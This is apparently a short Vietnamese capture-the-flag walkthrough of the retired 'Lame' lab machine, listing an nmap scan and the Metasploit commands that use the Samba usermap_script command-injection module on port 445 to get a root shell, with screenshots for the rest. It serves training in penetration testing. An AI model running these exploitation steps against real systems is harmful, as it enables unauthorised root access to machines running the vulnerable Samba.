# Lame

- **Loại:** Machine
- **OS:** Linux
- **Độ khó:** Easy
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap (Samba smbd)` → `Metasploit (exploit/multi/samba/usermap_script trên port 445)` → `Root Shell`

---

# 1. Reconnaissance

## 1.1 Nmap

Quét cổng và phiên bản dịch vụ đang chạy trên mục tiêu:

```bash
sudo nmap -sV -sC -oA nmap 10.129.11.203
```

![step-01](images/step-01.png)

# 2. Exploit

## 2.1 Metasploit (Samba usermap_script)

Khai thác lỗ hổng command injection trong Samba thông qua module [samba/usermap_script](https://www.rapid7.com/db/modules/exploit/multi/samba/usermap_script/):

```text
msfconsole
search samba usermap
use exploit/multi/samba/usermap_script
```

![step-02](images/step-02.png)

Do khai thác qua port `139` không thành công, chuyển `RPORT` sang port `445` để thực thi payload và lấy root shell:

![step-03](images/step-03.png)

![step-04](images/step-04.png)
